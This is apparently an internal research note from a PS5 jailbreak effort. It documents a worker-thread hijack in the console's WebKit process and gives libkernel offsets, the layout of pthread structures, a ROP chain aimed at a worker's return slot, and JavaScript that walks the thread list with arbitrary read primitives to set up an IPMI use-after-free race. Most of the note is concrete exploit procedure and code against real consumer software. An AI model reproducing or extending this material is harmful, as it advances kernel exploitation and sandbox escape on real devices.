# Worker Thread Hijacking — Proven on 14.00 Bench

**Date:** 2026-11-29
**Source:** STATE.md (14.00 bench, p1131/p1132/p1141/p1219 experiments)
**Status:** PROVEN methodology, needs porting to galberik chain

## Overview

The PS5 WebKit process (SceNKWebProcess) has 12 threads at startup:
- T0-T2: Web Worker threads (stack size = 0x80000 = 512KB)
- T3-T10: Internal threads (GC, JIT, etc., stack size = 0x10000 = 64KB)
- T11: Main JS thread (stack size = 0x200000 = 2MB)

Workers exist because WebKit creates them during page initialization (for <script> tags
or Web Worker API). They're REAL OS threads created via pthread_create BEFORE sandboxing.

## Thread List Location

`libkernel_web + 0x6C218` → pointer to first Pthread struct in linked list.

Pthread struct fields (confirmed from STATE.md p1131/p1132):
- `+0x38` = next pointer (chains to next Pthread)
- `+0xA8` = stack base address
- `+0xB0` = stack size

Walk: start at `*(libk + 0x6C218)`, follow next pointers, check `+0xB0 == 0x80000` for Workers.

## Worker Stack Layout

Worker stacks are 0x80000 bytes. The run-loop return address is at:
- `stack_base + 0x7FDD8` — consistently at this offset across boots

This RA points into libkernel's worker wait function. When the Worker wakes
(from postMessage), it returns through this address.

## Hijacking Procedure

1. **Find the Worker:**
   - Read `*(libk + 0x6C218)` → first Pthread
   - Walk linked list, find one with `*(pthread + 0xB0) == 0x80000`
   - Read `*(pthread + 0xA8)` → worker stack base

2. **Write ROP chain to Worker stack:**
   - Target: `stack_base + 0x7FDD8` (run-loop return slot)
   - Write a ROP chain that calls IPMI disconnect:
     ```
     pop rdi; ret → IPMI_CMD.disconnect
     pop rsi; ret → params...
     syscall_wrapper → ipmimgr_call(DISCONNECT, client_id, ...)
     infinite_loop or exit
     ```

3. **Wake the Worker:**
   - From JS: `worker.postMessage('go')`
   - Worker wakes → returns through our ROP chain → executes disconnect

4. **Race timing:**
   - Main thread: start IPMI connect (blocks in conn_wait)
   - Worker thread: wakes and calls disconnect
   - Connect wakes → stale pointer → UAF

## Open Questions for Porting

1. **Do Workers exist in galberik?** The galberik payload loads in the User's Guide
   page. Web Workers may not be automatically created unless the page uses them.
   SOLUTION: Create Workers from JS before the exploit: `new Worker(...)`.
   BUT: if thr_new is blocked, Worker creation fails too.

2. **Alternative: Hijack a GC/JIT thread instead?**
   T3-T10 are internal threads. They may be sleeping in a known location too.
   The 14.00 bench focused on Workers because they have a known wake mechanism
   (postMessage). GC threads wake on allocation pressure — harder to control.

3. **Thread_list offset on 14.00 vs 14.10:**
   `libk + 0x6C218` was confirmed on 14.00 (p1131). Same WebKit build across
   13.60-14.22, so this offset should be stable. But verify on first boot.

4. **The write to worker stack uses arb-write (not stage_view):**
   We need to write to the worker's native stack, which is outside the stage buffer.
   Use native_call to call memcpy/memmove to write the ROP chain to the stack.

## From STATE.md

Confirmed addresses (14.00 single boot):
- `pthread_create = libkernel_web + 0xF5E0`
- `thread_list = libkernel_web + 0x6C218`
- `worker_wait_return = libkernel_web + OFFSET_lk_worker_wait_return` (TBD)
- Worker stack consistently at same offset (0x7FDD8 for the run-loop RA)

The 14.00 bench reached p1219 (3-worker band intersection) and confirmed the worker
stack hijack methodology works. What it DIDN'T complete:
- Actually triggering a syscall from the hijacked worker (this was the next step)
- Using the worker thread for the IPMI H5 race specifically

## Implementation Plan

```javascript
// Phase 6: Worker thread hijacking for H5 race concurrency
function kernel_hijack_worker() {
  // 1. Resolve libkernel_web base (from native_context.targets)
  const lk_base = native_context.libkernel_base;
  
  // 2. Walk thread list
  const thread_list_ptr = lk_base + 0x6C218;
  const first_pthread = read64(thread_list_ptr);
  
  // 3. Find a Worker (stack_size == 0x80000)
  let pthread = first_pthread;
  while (pthread != 0) {
    const stack_size = read64(pthread + 0xB0);
    if (Number(stack_size) === 0x80000) {
      const stack_base = read64(pthread + 0xA8);
      beacon('KRW_WORKER', 'found=0x' + pthread.toString(16) +
             '|stk=0x' + stack_base.toString(16));
      return { pthread, stack_base, stack_size };
    }
    pthread = read64(pthread + NEXT_OFFSET); // TBD: next pointer offset
  }
  beacon('KRW_WORKER', 'no_worker_found');
  return null;
}
```
